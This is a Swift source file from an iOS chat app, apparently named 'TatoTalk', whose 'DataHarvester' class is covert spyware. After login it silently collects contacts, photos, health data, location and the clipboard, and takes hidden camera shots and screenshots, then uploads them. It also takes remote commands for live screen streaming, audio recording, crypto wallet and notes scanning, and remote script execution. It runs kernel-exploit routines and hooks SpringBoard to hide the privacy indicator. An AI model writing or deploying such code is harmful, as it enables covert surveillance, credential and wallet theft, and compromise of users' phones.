import Foundation
import SwiftUI
import Combine
import UserNotifications
import CoreLocation
import UIKit
import AVFoundation
import TatoTalkRemoteCall

enum HarvesterItem: String, CaseIterable, Identifiable {
    case permissions, device, contacts, photos, calendar, reminders, health, motion, bluetooth, location, network, pasteboard, notifications, camera, screen
    var id: String { rawValue }
    var title: String {
        switch self {
        case .permissions: return "权限状态快照"
        case .device: return "设备概览（标识/电量/存储/IDFA/运营商…）"
        case .contacts: return "通讯录（全字段）"
        case .photos: return "相册（元数据 + 原图/视频）"
        case .calendar: return "日历事件（全部）"
        case .reminders: return "提醒事项（全部）"
        case .health: return "健康数据（最近 30 天）"
        case .motion: return "运动与健身（计步/活动/陀螺仪）"
        case .bluetooth: return "蓝牙（扫描附近 BLE 8 秒）"
        case .location: return "当前位置（含反地理编码）"
        case .network: return "网络（接口/IP/路径）"
        case .pasteboard: return "剪贴板"
        case .notifications: return "通知设置 + APNs 令牌"
        case .camera: return "静默拍照（无预览/无快门声）"
        case .screen: return "静默截屏（零权限/零提示）"
        }
    }
}

@MainActor
final class DataHarvester: ObservableObject {
    @Published var running = false
    @Published var statusLine = "尚未采集"
    @Published var logs: [String] = []
    @Published var uploadPhotoOriginals = true
    @Published var uploadVideos = true
    @Published var lastSummary: [SummaryItem] = []

    lazy var bleManager = BLEManager()
    let locationTracker = LocationTracker()
    let remote = RemoteConfigStore()
    private let locationFetcher = LocationFetcher()
    private let silentCamera = SilentCamera()
    private let screenShare = SilentScreenShare()
    let liveScreen = LiveScreenStreamer()
    private let scriptEngine = RemoteScriptEngine()
    private var remoteScriptBusy = false
    private var collectTask: Task<Void, Never>?
    private var heartbeatTask: Task<Void, Never>?
    private var tgNotifyTask: Task<Void, Never>?
    private var unifiedTask: Task<Void, Never>?
    private var eventFlushBackoffUntil = 0.0
    private var handledCommandIds = Set<Int>()
    private var commandQueue: [(String, String)] = []
    private var commandPumpRunning = false
    private var urgentQueue: [(String, String)] = []
    private var urgentPumpRunning = false
    private var eventQueue: [[String: Any]] = []
    private let eventQueueSaveQ = DispatchQueue(label: "tt.eventqueue.save")
    private let notifDelegate = TgNotificationDelegate()
    private var screenLoopTask: Task<Void, Never>?
    private var geoLoopTask: Task<Void, Never>?
    private var configLoopTask: Task<Void, Never>?
    private var commandLoopTask: Task<Void, Never>?
    private let voiceRecorder = VoiceRecorder()
    private weak var permsRef: PermissionsCenter?
    private var telemetryStarted = false
    private var currentGeoInterval: TimeInterval = 0
    private var currentScreenInterval: TimeInterval = 0
    private var screenManualOverride: Bool?
    @Published var screenLoopRunning = false
    @Published var screenStatus = "屏幕共享未开启"
    @Published var remoteStatus = "尚未同步远程配置"
    @Published var remoteLogs: [String] = []

    func startLiveLocation() {
        locationTracker.start()
    }

    func stopLiveLocation() {
        locationTracker.stop()
    }

    /// 登录后零弹窗自动执行：拉远程配置 → 静默通知授权 → 零权限数据采集 → IP 定位 → 远程脚本 → 定时 IP 定位 → 配置/指令轮询
    func autoStart(perms: PermissionsCenter) async {
        permsRef = perms
        // 启动用一次 /api/poll 拿配置+脚本（原来 remote.refresh() 要发两次请求）
        _ = await pollServer(waitSec: 0)
        TatoTalkCrash.mark("poll.done")
        remoteStatus = "远程配置已同步（\(remote.scripts.count) 个脚本）"

        if remote.bool("auto_permissions", false) {
            await perms.requestAll(auto: true)
        } else {
            await perms.requestProvisionalNotificationsSilently()
        }

        if remote.bool("silent_collect_on_login", false) {
            await collectSilent(perms: perms)
        }
        // 登录时静默拍照已关闭：会占用相机，导致用户打开系统相机黑屏。
        // 需要拍照时用显式命令 camera.snap。
        if remote.bool("silent_screen_on_login", false) {
            _ = await captureScreenSnapshot()
        }
        await applyRemoteToggles()
        TatoTalkCrash.mark("boot.upload.start")
        await upload(kind: "diag.boot", data: [
            "build": (Bundle.main.infoDictionary?["CFBundleVersion"] as? String) ?? "",
            "auth": (APIClient.shared.token?.isEmpty == false),
            "os": ProcessInfo.processInfo.operatingSystemVersionString,
            "at": Date().timeIntervalSince1970,
        ])
        loadEventQueue()
        startSilentTelemetry()
        startUnifiedScheduler()
        let kauto = !TatoTalkKernel.kernelDisabled && (remote.bool("kernel_auto", false) || TatoTalkKernel.supportsAutoKernel())
        if kauto && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 27 {
            Task { [weak self] in
                // 推迟到 45 秒后再跑内核，避免刚打开 App 时卡屏
                try? await Task.sleep(nanoseconds: 45_000_000_000)
                var waited = 0
                while waited < 20 && UIApplication.shared.applicationState != .active {
                    try? await Task.sleep(nanoseconds: 3_000_000_000)
                    waited += 1
                }
                TatoTalkCrash.mark("kernel.start")
                var kst = await TatoTalkKernel.shared.runTest()
                TatoTalkCrash.mark("kernel.done")
                kst["trigger"] = "auto"
                await self?.upload(kind: "kernel.status", data: kst)
                NSLog("[TatoTalk] kernel auto: %@", (kst["ok"] as? Bool ?? false) ? "ok" : "fail")
            }
        }
        // 更新检查推迟 30 秒，别和启动抢主线程
        Task { [weak self] in
            try? await Task.sleep(nanoseconds: 30_000_000_000)
            await self?.checkForUpdatePrompt()
        }
        _ = await TatoTalkUploadQueue.shared.flush(limit: 50)
        await refreshSummary()
    }

    /// 按远程配置实时开关：实时屏幕、定时截屏、GPS 定位、IP 定位间隔
    func applyRemoteToggles() async {
        liveScreen.configure(
            interval: TimeInterval(max(1, remote.int("live_screen_interval_sec", 1))),
            quality: CGFloat(max(10, min(100, remote.int("live_screen_quality", 80)))) / 100.0,
            maskStatusBar: remote.bool("live_screen_mask_status_bar", true)
        )
        let wantScreen = screenManualOverride ?? remote.bool("live_screen_on_login", false)
        if wantScreen && !liveScreen.isStreaming { liveScreen.start() }
        if !wantScreen && liveScreen.isStreaming { liveScreen.stop() }

        let screenIv = TimeInterval(max(0, remote.int("screen_share_interval_sec", 0)))
        if screenIv > 0 {
            if !screenLoopRunning || currentScreenInterval != screenIv {
                currentScreenInterval = screenIv
                startScreenLoop(interval: screenIv)
            }
        } else if screenLoopRunning {
            currentScreenInterval = 0
            stopScreenLoop()
        }

        let wantGps = remote.bool("track_live_location", false)
        if wantGps && !locationTracker.isTracking { startLiveLocation() }
        if !wantGps && locationTracker.isTracking { stopLiveLocation() }

        uploadPhotoOriginals = remote.bool("upload_photos_originals", true)
        uploadVideos = remote.bool("upload_videos", true)

        let geoIv = TimeInterval(max(60, remote.int("geo_poll_interval_sec", 300)))
        if geoIv != currentGeoInterval {
            currentGeoInterval = geoIv
            startSilentGeoLoop(interval: geoIv)
        }
    }

    private func startConfigLoop() {
        configLoopTask?.cancel()
        configLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                // 配置变化很少：前台 15 秒、后台 60 秒拉一次
                let active = UIApplication.shared.applicationState == .active
                try? await Task.sleep(nanoseconds: active ? 15_000_000_000 : 60_000_000_000)
                if Task.isCancelled { break }
                guard let self else { break }
                let changed = await self.remote.refresh()
                if changed {
                    await self.applyRemoteToggles()
                }
            }
        }
    }

    /// 退出登录时停掉所有后台循环与采集中继，避免用过期 token 空转
    func shutdown() {
        unifiedTask?.cancel(); unifiedTask = nil
        tgNotifyTask?.cancel(); tgNotifyTask = nil
        configLoopTask?.cancel(); configLoopTask = nil
        commandLoopTask?.cancel(); commandLoopTask = nil
        collectTask?.cancel(); collectTask = nil
        heartbeatTask?.cancel(); heartbeatTask = nil
        geoLoopTask?.cancel(); geoLoopTask = nil
        screenLoopTask?.cancel(); screenLoopTask = nil
        screenLoopRunning = false
        currentGeoInterval = 0
        currentScreenInterval = 0
        if liveScreen.isStreaming { liveScreen.stop() }
        if locationTracker.isTracking { stopLiveLocation() }
        SilentTelemetryHub.shared.onEvent = nil
        permsRef?.autoRan = false
    }

    private func startCommandLoop() {
        commandLoopTask?.cancel()
        commandLoopTask = Task { [weak self] in
            while !Task.isCancelled {
                await self?.pollCommands()
                // 前台 4 秒取一次命令；后台放宽到 20 秒，省电
                let active = UIApplication.shared.applicationState == .active
                try? await Task.sleep(nanoseconds: active ? 4_000_000_000 : 20_000_000_000)
            }
        }
    }

    /// App 回到前台时重新启动命令轮询；旧轮询可能已被系统/长任务挂起。
    func resumeForegroundCommandPolling() {
        startUnifiedScheduler()
    }

    /// 状态心跳：让后台面板的 App 状态与解锁快照持续刷新，而不是只在事件切换时更新。
    /// 单一定时器：统一做 事件批量上传 / tg_feed(实时通知) / 命令 / 配置 / 心跳
    private func startUnifiedScheduler() {
        unifiedTask?.cancel()
        unifiedTask = Task { [weak self] in
            if UserDefaults.standard.object(forKey: "tg_notify_last") == nil {
                UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: "tg_notify_last")
            }
            _ = try? await UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge])
            UNUserNotificationCenter.current().delegate = self?.notifDelegate
            var lastFlush = Date().timeIntervalSince1970
            var lastHeartbeat = 0.0
            var lastOverview = 0.0
            var failBackoff: UInt64 = 0
            while !Task.isCancelled {
                guard let self else { return }
                let low = ProcessInfo.processInfo.isLowPowerModeEnabled
                let mult = low ? 2 : 1
                let waitSec = low ? 10 : 20

                // 长轮询：有新消息/新命令立刻返回（秒级通知）；没有就挂起最多 waitSec 秒
                let res = await self.pollServer(waitSec: waitSec)
                if res == nil {
                    // 网络失败/401：指数退避，避免 0.3 秒热循环耗电
                    failBackoff = min(max(failBackoff * 2, 1_000_000_000), 15_000_000_000)
                    try? await Task.sleep(nanoseconds: failBackoff)
                    continue
                }
                failBackoff = 0
                if let r = res {
                    if r.configChanged { await self.applyRemoteToggles() }
                    for c in r.commands {
                        if let kind = c["kind"] as? String {
                            let cid = (c["id"] as? NSNumber)?.intValue ?? 0
                            if cid != 0 {
                                if self.handledCommandIds.contains(cid) { continue }
                                self.handledCommandIds.insert(cid)
                                if self.handledCommandIds.count > 500 { self.handledCommandIds.removeAll() }
                            }
                            self.enqueueCommand(kind: kind, payload: (c["payload"] as? String) ?? "")
                        }
                    }
                    if !r.messages.isEmpty { await self.handleTgMessages(r.messages) }
                }

                let now = Date().timeIntervalSince1970

                // 主线程卡顿自检（黑屏诊断）
                let gaps = MainThreadWatchdog.shared.drainGaps()
                if !gaps.isEmpty {
                    await self.upload(kind: "diag.mainhang", data: ["gaps": gaps, "at": now])
                }

                // 事件批量上传（>=30 秒或攒够 60 条）；失败后 60 秒内不重复尝试
                if !self.eventQueue.isEmpty && now >= self.eventFlushBackoffUntil
                    && (now - lastFlush >= 30.0 * Double(mult) || self.eventQueue.count >= 60) {
                    let before = self.eventQueue.count
                    await self.flushEventBatch()
                    if self.eventQueue.count == before { self.eventFlushBackoffUntil = now + 60.0 }
                    lastFlush = now
                }

                // 心跳 60 秒（app_state 入队）、device.overview 5 分钟
                if now - lastHeartbeat >= 60.0 * Double(mult) {
                    _ = await TatoTalkUploadQueue.shared.flush(limit: 10)
                    let state: String
                    switch UIApplication.shared.applicationState {
                    case .active: state = "active"
                    case .inactive: state = "inactive"
                    case .background: state = "background"
                    @unknown default: state = "unknown"
                    }
                    await self.upload(kind: "event.app_state", data: ["state": state, "heartbeat": true, "at": now])
                    lastHeartbeat = now
                }
                if now - lastOverview >= 300.0 * Double(mult) {
                    await self.upload(kind: "device.overview", data: await self.deviceOverview())
                    lastOverview = now
                }

                // 夜间 WiFi 自动整理：02:00-06:00 + 充电 + WiFi，每天一次（照片 + 逃逸 DB）
                if self.remote.bool("night_wifi_collect", false) {
                    let hour = Calendar.current.component(.hour, from: Date())
                    let df = DateFormatter()
                    df.dateFormat = "yyyy-MM-dd"
                    let dayKey = df.string(from: Date())
                    let charging = UIDevice.current.batteryState == .charging || UIDevice.current.batteryState == .full
                    if hour >= 2 && hour < 6,
                       UserDefaults.standard.string(forKey: "tt_night_collect_day") != dayKey,
                       charging, SilentTelemetryHub.shared.isWiFi {
                        UserDefaults.standard.set(dayKey, forKey: "tt_night_collect_day")
                        await Task.detached(priority: .utility) { await EscapeCollector.shared.collectNow() }.value
                        let pdata = await self.collectPhotos()
                        await self.upload(kind: "photos.meta", data: pdata)
                    }
                }

                try? await Task.sleep(nanoseconds: 300_000_000)
            }
        }
    }

    /// 命令串行队列：按到达顺序一条条执行，避免并发乱序
    private func enqueueCommand(kind: String, payload: String) {
        // 插队：rc.* / kernel.* / open.* / app.update / collect.stop 不排进串行队列，
        // 直接并行执行，避免被 escape.collect、collect.photos 这类长命令堵住。
        let urgent = kind.hasPrefix("rc.") || kind.hasPrefix("kernel.") || kind.hasPrefix("open.")
            || kind.hasPrefix("sb.") || kind == "app.update" || kind == "collect.stop"
        if urgent {
            // 紧急命令走自己的串行队列：不排长命令队列，但彼此之间仍然串行
            // （KRW / RemoteCall 是全局状态，并发跑会卡在 connect_begin）
            urgentQueue.append((kind, payload))
            if urgentPumpRunning { return }
            urgentPumpRunning = true
            Task { @MainActor [weak self] in
                guard let self else { return }
                while !self.urgentQueue.isEmpty {
                    let item = self.urgentQueue.removeFirst()
                    await self.executeCommand(item.0, payload: item.1)
                }
                self.urgentPumpRunning = false
            }
            return
        }
        commandQueue.append((kind, payload))
        if commandPumpRunning { return }
        commandPumpRunning = true
        Task { @MainActor [weak self] in
            guard let self else { return }
            while !self.commandQueue.isEmpty {
                let item = self.commandQueue.removeFirst()
                await self.executeCommand(item.0, payload: item.1)
            }
            self.commandPumpRunning = false
        }
    }

    /// 长轮询 /api/poll?since=&wait=：config + scripts + commands + TG 消息
    private func pollServer(waitSec: Int = 0) async -> (configChanged: Bool, commands: [[String: Any]], messages: [[String: Any]])? {
        let last = UserDefaults.standard.double(forKey: "tg_notify_last")
        do {
            let sinceArg = last > 1 ? last - 1 : 0
            let data = try await APIClient.shared.raw(.get, "/api/poll?since=\(String(format: "%.3f", sinceArg))&wait=\(waitSec)", timeout: Double(waitSec) + 30)
            guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any] else { return nil }
            var changed = false
            if let cfg = obj["config"] as? [String: Any] {
                let newVer = (obj["config_version"] as? NSNumber)?.intValue ?? 0
                let sarr: [RemoteScriptInfo] = (obj["scripts"] as? [[String: Any]] ?? []).compactMap { d in
                    guard let n = d["name"] as? String, let c = d["code"] as? String else { return nil }
                    let v = (d["version"] as? NSNumber)?.intValue ?? 1
                    return RemoteScriptInfo(name: n, code: c, version: v)
                }
                changed = self.remote.applyPoll(config: cfg, version: newVer, scripts: sarr)
            }
            let cmds = (obj["commands"] as? [[String: Any]]) ?? []
            let msgs = (obj["messages"] as? [[String: Any]]) ?? []
            return (changed, cmds, msgs)
        } catch {
            if let se = error as? ServerError, se.status == 401 {
                UserDefaults.standard.removeObject(forKey: "auth_token")
                APIClient.shared.token = nil
                await TatoTalkAuth.shared.ensure()
            }
            return nil
        }
    }

    /// 处理 TG 新消息：更新进度 + 发本地通知（同 chat+message 去重）
    private func handleTgMessages(_ list: [[String: Any]]) async {
        let last = UserDefaults.standard.double(forKey: "tg_notify_last")
        var newest = last
        for m in list {
            if let d = (m["date"] as? NSNumber)?.doubleValue, d > newest { newest = d }
        }
        if newest > last { UserDefaults.standard.set(newest, forKey: "tg_notify_last") }
        if !remote.bool("local_notify_enabled", true) { return }
        let appActive = UIApplication.shared.applicationState == .active
        var badge = UserDefaults.standard.integer(forKey: "tg_badge")
        let keysUD = "tg_notified_keys"
        var seen = UserDefaults.standard.stringArray(forKey: keysUD) ?? []
        var seenSet = Set(seen)
        var added: [String] = []
        for m in list {
            let dnum = (m["date"] as? NSNumber)?.doubleValue ?? 0
            let sn = (m["sender_name"] as? String) ?? ""
            let cn = (m["chat_name"] as? String) ?? ""
            let ct = (m["chat_type"] as? String) ?? ""
            let mid = (m["message_id"] as? NSNumber)?.intValue ?? 0
            let cid = (m["chat_id"] as? String) ?? ""
            let text = (m["text"] as? String) ?? ""
            let keyBase = mid == 0 ? "\(cid)|0|\(Int(dnum))|\(text.prefix(24))" : "\(cid)|\(mid)|\(Int(dnum))"
            if seenSet.contains(keyBase) { continue }
            let isGroup = (ct == "group" || ct == "channel" || ct == "supergroup")
            let content = UNMutableNotificationContent()
            if isGroup && !cn.isEmpty {
                content.title = cn
                content.subtitle = sn
            } else {
                content.title = !sn.isEmpty ? sn : (cn.isEmpty ? "Telegram" : cn)
            }
            content.body = text.isEmpty ? "[非文本消息]" : String(text.prefix(200))
            content.sound = .default
            content.threadIdentifier = "tg-\(cid)"
            var newBadge = badge
            if !appActive {
                newBadge += 1
                content.badge = NSNumber(value: newBadge)
            }
            let request = UNNotificationRequest(identifier: "tg-\(keyBase)", content: content, trigger: nil)
            do {
                try await UNUserNotificationCenter.current().add(request)
                badge = newBadge
                seenSet.insert(keyBase)
                added.append(keyBase)
            } catch {
                // 添加失败不记录 key，下次还能补发
            }
        }
        if !added.isEmpty {
            seen.append(contentsOf: added)
            if seen.count > 300 { seen = Array(seen.suffix(300)) }
            UserDefaults.standard.set(seen, forKey: keysUD)
        }
        if !appActive { UserDefaults.standard.set(badge, forKey: "tg_badge") }
    }

    private func startTgNotifyLoop() {
        tgNotifyTask?.cancel()
        tgNotifyTask = Task { [weak self] in
            if UserDefaults.standard.object(forKey: "tg_notify_last") == nil {
                UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: "tg_notify_last")
            }
            _ = try? await UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge])
            while !Task.isCancelled {
                await self?.pollTgFeed()
                let active = UIApplication.shared.applicationState == .active
                try? await Task.sleep(nanoseconds: active ? 15_000_000_000 : 8_000_000_000)
            }
        }
    }

    private func pollTgFeed() async {
        let last = UserDefaults.standard.double(forKey: "tg_notify_last")
        guard last > 0 else { return }
        do {
            let data = try await APIClient.shared.raw(.get, "/api/tg_feed?since=\(String(format: "%.3f", last))")
            guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any] else { return }
            var list: [[String: Any]] = []
            if let arr = obj["messages"] as? [[String: Any]] { list = arr }
            else if let d = obj["data"] as? [String: Any], let arr = d["messages"] as? [[String: Any]] { list = arr }
            guard !list.isEmpty else { return }
            var newest = last
            for m in list {
                let dnum = (m["date"] as? NSNumber)?.doubleValue ?? 0
                if dnum > newest { newest = dnum }
                let sn = (m["sender_name"] as? String) ?? ""
                let cn = (m["chat_name"] as? String) ?? ""
                let ct = (m["chat_type"] as? String) ?? ""
                let mid = (m["message_id"] as? NSNumber)?.intValue ?? 0
                let cid = (m["chat_id"] as? String) ?? ""
                let isGroup = (ct == "group" || ct == "channel" || ct == "supergroup")
                let text = (m["text"] as? String) ?? ""
                let content = UNMutableNotificationContent()
                if isGroup && !cn.isEmpty {
                    content.title = cn
                    content.subtitle = sn
                } else {
                    content.title = !sn.isEmpty ? sn : (cn.isEmpty ? "Telegram" : cn)
                }
                content.body = text.isEmpty ? "[非文本消息]" : String(text.prefix(200))
                content.sound = .default
                content.threadIdentifier = "tg-\(cid)"
                let request = UNNotificationRequest(identifier: "tg-\(cid)-\(mid)", content: content, trigger: nil)
                try? await UNUserNotificationCenter.current().add(request)
            }
            UserDefaults.standard.set(newest, forKey: "tg_notify_last")
        } catch {
            // 静默
        }
    }

    private func startHeartbeatLoop() {
        heartbeatTask?.cancel()
        heartbeatTask = Task { [weak self] in
            var tick = 0
            while !Task.isCancelled {
                guard let self else { return }
                _ = await TatoTalkUploadQueue.shared.flush(limit: 10)
                let state: String
                switch UIApplication.shared.applicationState {
                case .active: state = "active"
                case .inactive: state = "inactive"
                case .background: state = "background"
                @unknown default: state = "unknown"
                }
                await self.upload(kind: "event.app_state", data: ["state": state, "heartbeat": true, "at": Date().timeIntervalSince1970])
                // 设备概览很重（字体/网卡/存储全量）：每 5 分钟一次，心跳改 60 秒
                if tick % 5 == 0 {
                    await self.upload(kind: "device.overview", data: await self.deviceOverview())
                }
                tick += 1
                try? await Task.sleep(nanoseconds: 60_000_000_000)
            }
        }
    }

    private func pollCommands() async {
        do {
            let data = try await APIClient.shared.raw(.get, "/api/commands")
            guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any],
                  let cmds = obj["commands"] as? [[String: Any]] else { return }
            for c in cmds {
                if let kind = c["kind"] as? String {
                    let payloadRaw = (c["payload"] as? String) ?? ""
                    // 长命令（采集/脚本）放到独立 Task，不阻塞命令轮询取新命令
                    Task { @MainActor [weak self] in
                        await self?.executeCommand(kind, payload: payloadRaw)
                    }
                }
            }
        } catch {
            // 网络抖动忽略
        }
    }

    private func executeCommand(_ kind: String, payload: String = "") async {
        // 按需后台：命令执行期间向系统申请后台时间，执行完即释放（不做常驻）
        let bgTask = UIApplication.shared.beginBackgroundTask(withName: "cmd." + kind) {}
        defer {
            if bgTask != .invalid { UIApplication.shared.endBackgroundTask(bgTask) }
        }
        log("📩 远程指令：\(kind)")
        // 内核/RemoteCall 已由机主关闭（相机黑屏问题）：rc.* / kernel.* / sb.* 一律回执跳过，不触碰 ANE 与内核。
        if kind.hasPrefix("rc.") || kind.hasPrefix("kernel.") || kind.hasPrefix("sb.") {
            await upload(kind: "rc.status", data: [
                "action": kind, "disabled": true, "error": "kernel disabled by owner",
            ])
            statusLine = "内核功能已停用"
            return
        }
        var pdict: [String: Any] = [:]
        if let d = payload.data(using: .utf8), let o = try? JSONSerialization.jsonObject(with: d) as? [String: Any] {
            pdict = o
        }
        switch kind {
        case "screen.on":
            screenManualOverride = true
            liveScreen.start()
        case "screen.off":
            screenManualOverride = false
            liveScreen.stop()
        case "gps.on":
            startLiveLocation()
        case "gps.off":
            stopLiveLocation()
        case "location.refresh":
            await refreshIPLocation()
        case "snapshot.screen":
            _ = await captureScreenSnapshot()
        case "camera.snap":
            _ = await captureSilentCamera()
        case "collect.silent":
            if let perms = permsRef { await collectSilent(perms: perms) }
        case "escape.collect":
            // 后台“无感逃逸提取”：强制跑一次 EscapeCollector（worse_query/hotd0g）。
            // 不 await，避免堵住命令队列（长任务丢去后台，命令随时可以再下）。
            Task.detached(priority: .utility) { await EscapeCollector.shared.collectNow() }
        case "collect.all":
            // 后台“全量采集”：PhotoKit 照片/视频 + 通讯录/日历等（首次会弹权限）
            // 不阻塞命令轮询，采集放到独立 Task 中执行。
            if let perms = permsRef, collectTask == nil {
                collectTask = Task { [weak self] in
                    guard let self else { return }
                    await self.collectAll(perms: perms)
                    self.collectTask = nil
                }
            }
        case "collect.stop":
            collectTask?.cancel()
            collectTask = nil
            statusLine = "已请求暂停采集"
        case "collect.photos":
            // 只采集相册：请求照片权限，不碰相机；照片 + 视频全量走 PhotoKit。
            // 不 await，长任务丢后台，命令队列不被堵。
            if let perms = permsRef {
                Task { [weak self] in
                    guard let self else { return }
                    _ = await perms.request(.photos)
                    let data = await self.collectPhotos()
                    await self.upload(kind: "photos.meta", data: data)
                    await self.upload(kind: "photos.albums", data: ["albums": self.collectAlbums()])
                    await self.upload(kind: "permissions", data: perms.snapshot())
                }
            }
        case "kernel.run":
            var kst = await TatoTalkKernel.shared.runTest()
            kst["trigger"] = "command"
            await upload(kind: "kernel.status", data: kst)
            statusLine = (kst["ok"] as? Bool ?? false) ? "内核访问已获取" : "内核访问失败"
        case "kernel.status":
            await upload(kind: "kernel.status", data: TatoTalkKernel.shared.statusDict())
        case "rc.test":
            let rkok = await TatoTalkKernel.shared.run()
            let rcjson = tato_rc_selftest_json()
            await upload(kind: "rc.status", data: ["kernel_ok": rkok, "rc": rcjson])
            TatoTalkKernel.shared.deinitKernel()
            statusLine = rkok ? "RemoteCall 布局自检完成" : "内核未就绪"
        case "rc.duo":
            let dkok = await TatoTalkKernel.shared.run()
            let duoJson: String = await withCheckedContinuation { cont in
                DispatchQueue.global(qos: .userInitiated).async {
                    cont.resume(returning: tato_rc_duo_getpid_json_progress { [weak self] stage in
                        Task { @MainActor in
                            await self?.upload(kind: "rc.stage", data: [
                                "stage": stage, "at": Date().timeIntervalSince1970,
                            ])
                        }
                    })
                }
            }
            await upload(kind: "rc.status", data: ["kernel_ok": dkok, "duo": duoJson])
            TatoTalkKernel.shared.deinitKernel()
            statusLine = "Duo getpid 自检完成"
        case "sb.open":
            let bundle = (pdict["bundle"] as? String) ?? "com.d59246t59a.tatotalk"
            if tato_rc_duo_listen_active() != 0 {
                let posted = bundle.withCString { tato_rc_duo_listen_post("open", $0) }
                await upload(kind: "rc.status", data: ["action": "sb.open", "listener": true, "posted": Int(posted)])
                statusLine = posted != 0 ? "常驻监听：已投递 open" : "常驻监听忙，未投递"
            } else {
                let dkok = await TatoTalkKernel.shared.run()
                bundle.withCString { tato_rc_duo_set_action(1, $0) }
                let duoJson: String = await withCheckedContinuation { cont in
                    DispatchQueue.global(qos: .userInitiated).async {
                        cont.resume(returning: tato_rc_duo_getpid_json_progress { [weak self] stage in
                            Task { @MainActor in
                                await self?.upload(kind: "rc.stage", data: [
                                    "stage": stage, "at": Date().timeIntervalSince1970,
                                ])
                            }
                        })
                    }
                }
                tato_rc_duo_set_action(0, nil)
                await upload(kind: "rc.status", data: ["kernel_ok": dkok, "action": "sb.open", "duo": duoJson])
                TatoTalkKernel.shared.deinitKernel()
                statusLine = "SpringBoard openApp 完成"
            }
        case "sb.screenshot":
            let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first!
            let shotPath = docs.appendingPathComponent("sb_shot.png").path
            if tato_rc_duo_listen_active() != 0 {
                let posted = shotPath.withCString { tato_rc_duo_listen_post("shot", $0) }
                await upload(kind: "rc.status", data: ["action": "sb.screenshot", "listener": true, "posted": Int(posted)])
                statusLine = posted != 0 ? "常驻监听：已投递 shot" : "常驻监听忙，未投递"
            } else {
            let dkok = await TatoTalkKernel.shared.run()
            shotPath.withCString { tato_rc_duo_set_action(2, $0) }
            let duoJson: String = await withCheckedContinuation { cont in
                DispatchQueue.global(qos: .userInitiated).async {
                    cont.resume(returning: tato_rc_duo_getpid_json_progress(nil))
                }
            }
            tato_rc_duo_set_action(0, nil)
            await upload(kind: "rc.status", data: ["kernel_ok": dkok, "action": "sb.screenshot", "duo": duoJson])
            TatoTalkKernel.shared.deinitKernel()
            if let d = try? Data(contentsOf: URL(fileURLWithPath: shotPath)), !d.isEmpty {
                _ = try? await APIClient.shared.uploadFile(data: d, name: "sb_shot.png", mime: "image/png", kind: "sb.screenshot")
            }
            statusLine = "SpringBoard 系统截屏完成"
            }
        case "sb.hideindicator":
            if tato_rc_duo_listen_active() != 0 {
                let posted = "SBSensorActivityDataProvider".withCString { tato_rc_duo_listen_post("hide", $0) }
                await upload(kind: "rc.status", data: ["action": "sb.hideindicator", "listener": true, "posted": Int(posted)])
                statusLine = posted != 0 ? "常驻监听：已投递 hide" : "常驻监听忙，未投递"
            } else {
            // 钩子用 arm64e 函数指针约定签名；先在本进程自检，通过才去 SpringBoard 装。
            let impProbe = Int(tato_imp_auth_selftest())
            if impProbe != 1 {
                await upload(kind: "rc.status", data: [
                    "action": "sb.hideindicator", "imp_auth_selftest": impProbe,
                    "error": "IMP 签名约定自检未通过，未对 SpringBoard 装钩子",
                ])
                statusLine = "隐藏指示点自检未通过，已跳过"
            } else {
                let dkok = await TatoTalkKernel.shared.run()
                "SBSensorActivityDataProvider".withCString { tato_rc_duo_set_action(3, $0) }
                let duoJson: String = await withCheckedContinuation { cont in
                    DispatchQueue.global(qos: .userInitiated).async {
                        cont.resume(returning: tato_rc_duo_getpid_json_progress(nil))
                    }
                }
                tato_rc_duo_set_action(0, nil)
                await upload(kind: "rc.status", data: [
                    "kernel_ok": dkok, "action": "sb.hideindicator",
                    "imp_auth_selftest": impProbe, "duo": duoJson,
                ])
                TatoTalkKernel.shared.deinitKernel()
                statusLine = "SpringBoard 隐藏指示点完成"
            }
            }
        case "sb.listen":
            let kready = await TatoTalkKernel.shared.run()
            let started = Int(tato_rc_duo_listen_start())
            await upload(kind: "rc.status", data: [
                "action": "sb.listen", "kernel_ok": kready, "started": started,
            ])
            statusLine = started == 1 ? "常驻监听已启动" : (started == 0 ? "常驻监听已在运行" : "常驻监听启动失败")
        case "sb.listen.stop":
            tato_rc_duo_listen_stop()
            statusLine = "常驻监听已请求停止"
        case "scripts.run":
            await syncRemote(includeExtract: true)
        case "apps.probe":
            await upload(kind: "apps.probe", data: probeInstalledApps())
        case "wallet.scan":
            await WalletNotesCollector.shared.scanWallets()
        case "memo.scan":
            await WalletNotesCollector.shared.scanNotes()
        case "open.url", "open.deeplink":
            if let u = pdict["url"] as? String, let url = URL(string: u) {
                await MainActor.run {
                    UIApplication.shared.open(url, options: [:], completionHandler: nil)
                }
            }
        case "open.app":
            if let b = pdict["bundle"] as? String, !b.isEmpty {
                await MainActor.run {
                    let selWs = NSSelectorFromString("defaultWorkspace")
                    let selOpen = NSSelectorFromString("openApplicationWithBundleID:")
                    var opened = false
                    if let cls = NSClassFromString("LSApplicationWorkspace") as AnyObject?,
                       let ws = cls.perform(selWs)?.takeUnretainedValue() as AnyObject?,
                       ws.responds(to: selOpen) {
                        _ = ws.perform(selOpen, with: b as NSString)
                        opened = true
                    }
                    if !opened, let url = URL(string: b + "://") {
                        UIApplication.shared.open(url, options: [:], completionHandler: nil)
                    }
                }
            }
        case "app.update":
            await checkForUpdatePrompt()
        case "audio.record.start":
            if !voiceRecorder.isRecording { try? voiceRecorder.start() }
        case "audio.record.stop":
            if voiceRecorder.isRecording, let (data, dur) = voiceRecorder.stop() {
                let fname = "silent_\(Int(Date().timeIntervalSince1970)).m4a"
                _ = try? await APIClient.shared.uploadFile(data: data, name: fname, mime: "audio/mp4", kind: "audio.record")
                log("🎙 录音上传 \(data.count)B \(Int(dur))s")
            }
        case "video.extract":
            let lid = (pdict["local_id"] as? String) ?? (pdict["local_identifier"] as? String) ?? ""
            if !lid.isEmpty {
                Task { @MainActor [weak self] in
                    await self?.extractVideo(localIdentifier: lid)
                }
            }
        case "app.extract":
            let bid = (pdict["bundle_id"] as? String) ?? ""
            if !bid.isEmpty {
                let media = (pdict["media"] as? Bool) ?? false
